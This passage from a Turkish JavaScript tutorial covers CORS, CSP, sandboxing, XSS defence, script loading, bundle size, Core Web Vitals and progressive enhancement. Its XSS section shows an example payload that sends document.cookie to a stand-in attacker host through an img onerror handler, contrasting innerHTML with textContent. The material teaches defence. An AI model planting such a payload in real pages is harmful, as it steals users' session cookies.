| `https://api.magaza.example` | Hayır | Alan adı farklı (alt alan adı da farklı sayılır) |
| `https://magaza.example:8443` | Hayır | Port farklı (8443, varsayılan 443 değil) |

### CORS

Bazen başka bir kökenin verisini okumak gerçekten gerekir. Örneğin `https://magaza.example` sayfasının, verilerini `https://api.magaza.example` adresindeki API'den alması çok yaygındır. **Kökenler arası kaynak paylaşımı** (**Cross-Origin Resource Sharing**, CORS), sunucunun aynı köken politikasını **kendi verileri için** kontrollü biçimde gevşetmesini sağlar. Sunucu, hangi kökenlerin yanıtını okuyabileceğini yanıt başlıklarıyla bildirir:

```http
Access-Control-Allow-Origin: https://magaza.example
Access-Control-Allow-Methods: GET, POST
Access-Control-Allow-Headers: Content-Type, Authorization
```

Bu başlıklar sırasıyla şunu söyler: "`https://magaza.example` kökeninden gelen sayfalar benim yanıtlarımı okuyabilir; `GET` ve `POST` yöntemlerine ve `Content-Type` ile `Authorization` başlıklarına izin veriyorum." Tarayıcı yanıtta bu başlıkları görmezse, yanıt gelmiş olsa bile onu sayfadaki JavaScript'e vermez.

Bazı istekler için tarayıcı daha temkinlidir. Örneğin JSON gövdeli bir `POST` isteği (`Content-Type: application/json`) ya da özel başlıklar içeren bir istek göndermeden önce, sunucuya `OPTIONS` yöntemiyle "Böyle bir istek göndermeme izin veriyor musun?" diye sorar. Bu ön soruya **ön kontrol isteği** (**preflight request**) denir. Asıl istek ancak sunucu izin verirse gönderilir.

::: warning CORS sunucuyu değil kullanıcıyı korur
CORS kuralını uygulayan tarayıcıdır. `curl` gibi bir araç ya da başka bir sunucu, CORS başlıklarına hiç bakmadan istediği isteği gönderebilir ve cevabı okuyabilir. Bu yüzden CORS'u bir erişim kontrolü ya da kimlik doğrulama yöntemi olarak görmeyin; API'nizi korumak için sunucuda ayrıca kimlik doğrulaması yapın.
:::

### İçerik Güvenliği Politikası (CSP)

**İçerik Güvenliği Politikası** (**Content Security Policy**, CSP), sunucunun bir yanıt başlığıyla sayfaya "yalnızca şu kaynaklardan betik, stil, görsel ve bağlantı yükleyebilirsin" demesidir. Saldırgan sayfaya bir şekilde kod sokmayı başarsa bile, bu kod izin verilmeyen bir yerden geliyorsa tarayıcı onu çalıştırmaz. Bu yüzden CSP, aşağıda anlatılan XSS saldırılarına karşı güçlü bir ikinci savunma hattıdır:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.magaza.example; object-src 'none'; base-uri 'self'
```

Bu politika şunu söyler: Varsayılan olarak her şey yalnızca sitenin kendi kökeninden (`'self'`) yüklenebilir. Betikler ayrıca `https://cdn.magaza.example` adresinden de yüklenebilir. Eski eklenti içerikleri (`object-src`) hiç yüklenemez. Sayfanın temel adresi (`base-uri`) yalnızca kendi kökenine ayarlanabilir.

Böyle bir politika, HTML'in içine doğrudan yazılmış **satır içi** (**inline**) betikleri ve `onclick="…"` gibi olay özniteliklerini de engeller. Satır içi bir betik gerçekten gerekiyorsa, her isteğe özel tek kullanımlık bir değer (**nonce**) ya da betiğin içeriğinden hesaplanan bir parmak izi (**hash**) ile ona özel izin verilir.

### Kum havuzu

Tarayıcıdaki JavaScript bir **kum havuzu** (**sandbox**) içinde çalışır. Çocuk parkındaki kum havuzu gibi, kod kendi alanında istediği gibi oynayabilir ama dışarı çıkamaz: kullanıcının dosya sistemine, diğer programlara ve işletim sistemine doğrudan erişemez. Kamera, mikrofon, konum, bildirim ve pano gibi hassas yeteneklere yalnızca ilgili API'ler üzerinden ve çoğu zaman kullanıcının açık izniyle ulaşılır. Dosyalara erişim de kullanıcının kendi seçtiği dosyalarla sınırlıdır (`<input type="file">`, File System Access API). Başka bir sayfayı kendi sayfanıza gömerken kullandığınız `iframe` öğesinin `sandbox` özniteliği, gömülü içeriğin yapabileceklerini daha da kısıtlar.

### XSS: innerHTML ve textContent

**Siteler arası betik çalıştırma** (**Cross-Site Scripting**, XSS), saldırganın kendi betiğini sizin sayfanızda, sizin kullanıcınızın oturumuyla çalıştırmayı başarmasıdır. En yaygın yolu şudur: kullanıcıdan gelen bir metin (bir yorum, bir kullanıcı adı) sayfaya HTML olarak yazılır ve metnin içine gizlenmiş kod çalışır.

Bir yorum kutusuna saldırganın şu metni yazdığını düşünün:

```js
const yorum = '<img src="x" onerror="fetch(\'https://saldirgan.example/?c=\' + document.cookie)">'

// YANLIŞ: metin HTML olarak yorumlanır, onerror içindeki kod çalışır
kutu.innerHTML = yorum

// DOĞRU: metin düz yazı olarak eklenir, hiçbir kod çalışmaz
kutu.textContent = yorum
```

`innerHTML` satırında tarayıcı metni HTML olarak okur ve bir görsel öğesi oluşturur. `x` adında bir görsel olmadığı için yükleme başarısız olur ve tarayıcı `onerror` özniteliğindeki kodu çalıştırır. Bu kod, sayfayı okuyan kullanıcının çerezlerini (`document.cookie`) saldırganın sitesine gönderir. `textContent` satırında ise aynı metin yalnızca bir harf dizisi olarak ekranda görünür.

::: danger Kullanıcıdan gelen içeriği HTML olarak yazmayın
Kullanıcıdan gelen hiçbir metni (yorum, ad, adres, adres çubuğundaki parametreler) `innerHTML`, `outerHTML`, `insertAdjacentHTML` ya da `document.write` ile sayfaya eklemeyin. `textContent` kullanın. HTML gerçekten gerekiyorsa metni DOMPurify gibi güvenilir bir temizleyiciden geçirin ve CSP ile ek koruma sağlayın.
:::

## Performans

### JavaScript neden pahalıdır?

Tarayıcı için JavaScript, aynı boyuttaki bir görselden çok daha pahalıdır. Bir görsel indirilir ve çözülür; bu iş çoğu zaman sayfanın geri kalanını bekletmeden yapılır. Bir JavaScript dosyası ise üç aşamadan geçer:

1. **İndirilir** (**download**): Süresi ağın hızına bağlıdır.
2. **Ayrıştırılır** (**parse**) ve **derlenir** (**compile**): Tarayıcı kodu okur ve çalıştırılabilir bir biçime çevirir. Bu iş işlemci gücüne bağlıdır; düşük güçlü telefonlarda masaüstü bilgisayarlara göre kat kat yavaştır.
3. **Çalıştırılır** (**execute**): Kod, sayfanın **ana iş parçacığında** (**main thread**) çalışır.

Son madde önemlidir. **İş parçacığı** (**thread**), bir programın içinde kendi başına ilerleyen bir iş hattıdır. Sayfanızın JavaScript'i, tıklamalara tepki verme ve ekranı yeniden çizme işleriyle **aynı** hatta çalışır. Bu hat bir JavaScript işiyle meşgulken tarayıcı tıklamalara cevap veremez ve ekranı güncelleyemez; kullanıcı sayfanın donduğunu hisseder.

Ana iş parçacığını 50 milisaniyeden uzun süre meşgul eden işlere **uzun görev** (**long task**) denir. Uzun görevler, bir sayfanın "takılıyor" ya da "donuyor" gibi hissettirmesinin başlıca nedenidir. Ayrıntılar: [Browser Runtime](./browser-runtime).

### Betik yükleme: defer, async ve type="module"

Bir `<script>` öğesine yazdığınız öznitelikler, betiğin ne zaman indirileceğini ve ne zaman çalışacağını belirler. Yanlış seçim, sayfanın görünmesini geciktirebilir:

| Yazım | İndirme | Ne zaman çalışır? | Sıra korunur mu? | HTML'in okunmasını durdurur mu? |
| --- | --- | --- | --- | --- |
| `<script src>` | HTML'in okunmasını durdurarak | İner inmez | Evet | Evet (indirme ve çalışma boyunca) |
| `<script src async>` | HTML okunurken arka planda | İner inmez | Hayır | Yalnızca çalıştığı an |
| `<script src defer>` | HTML okunurken arka planda | HTML'in tamamı okunduktan sonra, `DOMContentLoaded` ("DOM hazır") olayından önce | Evet | Hayır |
| `<script type="module">` | HTML okunurken arka planda | Varsayılan olarak `defer` gibi | Evet | Hayır |
| `<script type="module" async>` | HTML okunurken arka planda | Modül ve bağımlılıkları inince | Hayır | Yalnızca çalıştığı an |

```html
<!-- Sayfanın kendi kodu: sayfadaki öğelere ihtiyaç duyar, sırası önemlidir -->
<script src="/js/app.js" defer></script>

<!-- Sayfadan bağımsız üçüncü taraf betik (ziyaret istatistiği gibi): sırası önemli değil -->
<script src="https://analitik.example/a.js" async></script>

<!-- ES modülü: kendi kapsamı vardır, kendiliğinden katı modda çalışır -->
<script type="module" src="/js/main.js"></script>
```

Kısaca: sayfanın kendi kodu için `defer` ya da `type="module"`, sayfadan bağımsız betikler için `async` kullanın. Katı mod (**strict mode**), dilin bazı hataya açık davranışlarını yasaklayan bir çalışma biçimidir; [Katı mod (Strict Mode)](../02-basic-syntax/strict-mode) konusunda anlatılır. Her seçeneğin neden böyle davrandığı [JavaScript ve HTML ilişkisi](./javascript-and-html) konusunda adım adım açıklanır.

### Paket boyutu, kod bölme ve tembel yükleme

Modern projelerde onlarca, yüzlerce JavaScript dosyası yazılır ve kullanılan kütüphaneler de bunlara eklenir. **Paketleyici** (**bundler**) adı verilen araçlar (Vite, webpack, esbuild gibi) bu dosyaları tarayıcıya gönderilecek birkaç büyük dosyada birleştirir. Bu dosyalara **paket** (**bundle**) denir. Paket ne kadar büyükse indirme, ayrıştırma ve çalıştırma o kadar uzun sürer. Paketi küçültmenin başlıca yolları şunlardır:

- **Kod bölme** (**code splitting**): Uygulamayı tek büyük paket yerine, sayfaya ya da özelliğe göre küçük parçalara (**chunk**) ayırmak. Kullanıcı yalnızca açtığı sayfanın parçasını indirir.
- **Tembel yükleme** (**lazy loading**): Bir parçayı en başta değil, ancak gerektiğinde yüklemek. JavaScript'te bunun yolu **dinamik içe aktarmadır** (**dynamic import**). Aşağıdaki örnekte büyük bir grafik kütüphanesi yalnızca kullanıcı "Grafiği göster" düğmesine basarsa indirilir:

```js
const grafikDugmesi = document.querySelector('#grafik-goster')

grafikDugmesi.addEventListener('click', async () => {
  // Grafik kodu yalnızca kullanıcı isterse, şimdi indirilir
  const { grafikCiz } = await import('./grafik.js')
  grafikCiz(document.querySelector('#alan')) // İndirilen fonksiyonla grafiği çiz
})
```

Düğmeye hiç basmayan kullanıcı `grafik.js` dosyasını hiç indirmez. `import(...)` dosyayı ancak çağrıldığı anda yükler ve `await` yüklemenin bitmesini bekler.

- **Ağaç sallama** (**tree shaking**): Paketleyicinin, kütüphanelerden kullanmadığınız parçaları pakete koymaması. Ağacı sallayınca kuru yaprakların dökülmesine benzetilir.
- **Küçültme** (**minification**) ve **sıkıştırma** (**compression**, gzip, Brotli): Dosyayı kısaltmak ve ağ üzerinden sıkıştırılmış olarak göndermek; aktarılan bayt sayısı azalır.
- **Önbellekleme** (**caching**): Dosya adına içeriğinden hesaplanan kısa bir parmak izi (**content hash**) eklemek (`app.3f9a1c.js`) ve sunucunun tarayıcıya "bu dosyayı uzun süre sakla" demesi (`Cache-Control`). İçerik değişince dosyanın adı da değişeceği için tarayıcı eski dosyayı yanlışlıkla kullanmaz.
- Görseller ve `iframe`'ler için HTML'deki `loading="lazy"` özniteliği: Tarayıcı onları ancak kullanıcı sayfada onlara yaklaştığında indirir.

### Core Web Vitals

Bir sayfanın hızlı olup olmadığını "bana hızlı geldi" diye değil, ölçerek bilmek gerekir. Google'ın tanımladığı **Core Web Vitals**, gerçek kullanıcıların deneyimini ölçen üç temel metriktir. Bir sitenin "iyi" sayılması için, ziyaretlerin en az %75'inde (75. yüzdelik dilim) bu değerlerin "iyi" eşiğinde kalması gerekir:

| Metrik | İngilizce | Neyi ölçer? | İyi |
| --- | --- | --- | --- |
| LCP | Largest Contentful Paint | Ekranda görünen en büyük içeriğin (büyük bir görsel ya da başlık bloğu) ne kadar sürede çizildiği: "Sayfa ne zaman doldu?" | ≤ 2,5 s |
| INP | Interaction to Next Paint | Kullanıcı tıkladıktan, dokunduktan ya da bir tuşa bastıktan sonra ekranın ne kadar sürede tepki verdiği: "Sayfa ne kadar çabuk cevap veriyor?" | ≤ 200 ms |
| CLS | Cumulative Layout Shift | Sayfa yüklenirken içeriğin beklenmedik biçimde kaymalarının toplamı: "Okurken metin yerinden oynuyor mu?" | ≤ 0,1 |

INP, Mart 2024'te **FID**'in (**First Input Delay**) yerini alarak Core Web Vitals'a girdi. FID yalnızca kullanıcının ilk etkileşiminin gecikmesini ölçerdi. INP ise sayfa açık kaldığı sürece bütün etkileşimlere bakar. Ağır client-side JavaScript en çok bu metriği bozar, çünkü ana iş parçacığı meşgulken tıklamalara cevap verilemez.

Bu metrikleri kendi sitenizde, gerçek ziyaretçilerden ölçmek için Google'ın `web-vitals` kütüphanesi kullanılabilir. Aşağıdaki kod her metrik ölçüldüğünde değerini konsola yazar; gerçek bir sitede bu değerler bir istatistik sunucusuna gönderilir:

```js
// Önce kurulum: npm install web-vitals
import { onCLS, onINP, onLCP } from 'web-vitals'

onLCP((metrik) => console.log('LCP', metrik.value)) // milisaniye
onINP((metrik) => console.log('INP', metrik.value)) // milisaniye
onCLS((metrik) => console.log('CLS', metrik.value)) // birimsiz puan
```

::: tip Akılda tutun
Kullanıcıya gönderdiğiniz her JavaScript satırının bir bedeli vardır: indirilir, okunur ve sayfanın tek iş hattında çalışır. En hızlı JavaScript, hiç gönderilmeyen ya da ancak gerektiğinde gönderilendir.
:::

## Aşamalı geliştirme ve noscript

**Aşamalı geliştirme** (**progressive enhancement**), sayfanın temel işlevini önce JavaScript'e ihtiyaç duymadan HTML ve CSS ile kurmak, ardından JavaScript ile zenginleştirmektir. Örneğin bir arama formu, JavaScript yoksa normal bir form gönderimiyle sonuç sayfasını açar; JavaScript varsa sonuçları sayfa yenilenmeden, siz yazarken gösterir. İki durumda da kullanıcı aradığını bulur.

Tersi yaklaşıma **zarif bozulma** (**graceful degradation**) denir: Önce tam özellikli sürüm yapılır, ardından eski ya da kısıtlı ortamlar için daha basit bir yedek sağlanır.

Aşamalı geliştirme neden önemlidir? Çünkü JavaScript'in çalışmaması için kullanıcının onu kapatması gerekmez:

- JavaScript dosyası yavaş bir ağda geç inebilir ya da hiç inmeyebilir.
- Bir tarayıcı eklentisi ya da bir kurumun ağı betiği engelleyebilir.
- Kodda yakalanmamış tek bir hata, sayfanın JavaScript'e bağlı bütün kısımlarını çalışmaz hale getirebilir.
- Bazı kullanıcılar JavaScript'i bilerek kapatır; bazı botlar ve araçlar JavaScript çalıştırmaz.

`<noscript>` öğesinin içeriği yalnızca JavaScript devre dışıyken gösterilir. Aşağıdaki örnekte arama formu JavaScript olmadan da çalışır (`action="/ara"` adresine normal bir istek gönderir); `<noscript>` yalnızca kullanıcıya ek bir bilgi verir:

```html
<form action="/ara" method="get" id="arama">
  <input name="q" type="search" required />
  <button>Ara</button>
</form>

<noscript>
  <p>Anlık sonuçlar için JavaScript'i etkinleştirin. Arama, JavaScript olmadan da çalışır.</p>
</noscript>
```

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| İstemci | Client | İsteği başlatan taraf; web'de genellikle tarayıcı. |
| Sunucu | Server | İsteği karşılayıp yanıt üreten taraf. |
| İstek / yanıt | Request / response | HTTP'de istemci ile sunucu arasındaki mesaj çifti. |
| Durum kodu | Status code | Yanıtın sonucunu belirten üç basamaklı sayı (200, 404, 500). |
| Betik | Script | Sayfaya `<script>` öğesiyle eklenen JavaScript kodu. |
| Olay | Event | Tarayıcıda olan bir şeyin (tıklama, yazma, yükleme) bildirimi. |
| Geri çağırma fonksiyonu | Callback | Sonra çağrılmak üzere başka bir koda teslim edilen fonksiyon. |
| Asenkron | Asynchronous | Sonucu beklerken programın durmadığı, sonuç gelince devam edilen çalışma biçimi. |
| Tek sayfalı uygulama | Single-Page Application (SPA) | Sayfa geçişlerini yeni belge yüklemeden JavaScript ile yapan uygulama. |
| İstemci tarafında render | Client-Side Rendering (CSR) | HTML'in tarayıcıda JavaScript ile üretilmesi. |
| Sunucu tarafında render | Server-Side Rendering (SSR) | HTML'in her istekte sunucuda üretilmesi. |
| Statik site üretimi | Static Site Generation (SSG) | HTML'in derleme sırasında üretilip dosya olarak sunulması. |
| Artımlı statik yeniden üretim | Incremental Static Regeneration (ISR) | Statik sayfaların arka planda belirli aralıklarla yeniden üretilmesi. |
| İçerik dağıtım ağı | Content Delivery Network (CDN) | Dosyaların kopyalarını kullanıcılara yakın sunuculardan veren ağ. |
| Hydration | Hydration | Sunucuda üretilmiş HTML'e tarayıcıda olay dinleyicilerinin ve durumun bağlanması. |
| Adalar mimarisi | Islands architecture | Yalnızca etkileşimli parçaların bağımsız olarak canlandırıldığı yaklaşım. |
| Köken | Origin | Şema + alan adı + port üçlüsü. |
| Aynı köken politikası | Same-origin policy (SOP) | Bir kökenin başka bir kökenin verisini okumasını engelleyen tarayıcı kuralı. |
| Kökenler arası kaynak paylaşımı | CORS | Sunucunun başlıklarla kökenler arası okumaya izin vermesi. |
| Ön kontrol isteği | Preflight request | Tarayıcının asıl istekten önce gönderdiği `OPTIONS` izin isteği. |
| İçerik Güvenliği Politikası | Content Security Policy (CSP) | Sayfanın hangi kaynaklardan ne yükleyebileceğini sınırlayan yanıt başlığı. |
| Kum havuzu | Sandbox | Kodun işletim sisteminden yalıtılmış, kısıtlı bir ortamda çalışması. |
| Siteler arası betik çalıştırma | Cross-Site Scripting (XSS) | Saldırganın kodunun bir sayfaya sokulup orada çalıştırılması. |
| İş parçacığı | Thread | Bir programın içinde kendi başına ilerleyen iş hattı. |
| Ana iş parçacığı | Main thread | Sayfanın JavaScript'inin, olayların ve ekran güncellemesinin yürüdüğü hat. |
| Uzun görev | Long task | Ana iş parçacığını 50 ms'den uzun meşgul eden iş. |
| Paket | Bundle | Paketleyicinin birçok dosyayı birleştirerek ürettiği JavaScript dosyası. |
| Kod bölme | Code splitting | Paketi küçük, gerektiğinde yüklenen parçalara ayırmak. |
| Tembel yükleme | Lazy loading | Bir kaynağı ancak gerektiğinde yüklemek. |
| Aşamalı geliştirme | Progressive enhancement | Temel işlevi JavaScript'siz kurup JavaScript ile zenginleştirmek. |

## Özet

::: tip Özet
- Client-side JavaScript, sunucudan indirilip kullanıcının cihazında, tarayıcıda çalışan koddur. İstemci ile sunucu HTTP istek–yanıt çiftleriyle konuşur.
- Görevleri: sayfayı (DOM'u) değiştirmek, olaylara tepki vermek, formları anında denetlemek, `fetch` ile sayfa yenilenmeden veri alışverişi yapmak, veriyi tarayıcıda saklamak, SPA'larda sayfa geçişini yönetmek ve animasyon.
- HTML'in nerede ve ne zaman üretildiği (CSR, SSR, SSG, ISR), içeriğin ne kadar çabuk görüneceğini, SEO'yu ve gönderilen JavaScript miktarını belirler. Hydration sunucu HTML'ini canlandırır; islands bu maliyeti azaltır.
- İstemci kodu herkese açıktır ve değiştirilebilir: gizli bilgi istemciye konmaz, her doğrulama sunucuda tekrarlanır. Aynı köken politikası, CORS, CSP ve kum havuzu tarayıcının güvenlik sınırlarını çizer; XSS'e karşı `textContent` kullanılır.
- JavaScript'in indirme, ayrıştırma, derleme ve çalıştırma maliyeti vardır ve ana iş parçacığını meşgul eder. `defer`, kod bölme ve tembel yükleme bu maliyeti azaltır. LCP, INP ve CLS gerçek kullanıcı deneyimini ölçer.
- Aşamalı geliştirmede sayfa JavaScript olmadan da çalışır; JavaScript deneyimi zenginleştirir.
:::

## Kaynaklar

- [MDN: Client-side web APIs](https://developer.mozilla.org/docs/Learn_web_development/Extensions/Client-side_APIs)
- [MDN: An overview of HTTP](https://developer.mozilla.org/docs/Web/HTTP/Guides/Overview)
- [MDN: Using the Fetch API](https://developer.mozilla.org/docs/Web/API/Fetch_API/Using_Fetch)
- [MDN: Same-origin policy](https://developer.mozilla.org/docs/Web/Security/Same-origin_policy)
- [MDN: Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/docs/Web/HTTP/Guides/CORS)
- [MDN: Content Security Policy](https://developer.mozilla.org/docs/Web/HTTP/Guides/CSP)
- [web.dev: Rendering on the Web](https://web.dev/articles/rendering-on-the-web)
- [web.dev: Web Vitals](https://web.dev/articles/vitals)
- [web.dev: Interaction to Next Paint (INP)](https://web.dev/articles/inp)
- [HTML Standard: The script element](https://html.spec.whatwg.org/multipage/scripting.html#the-script-element)
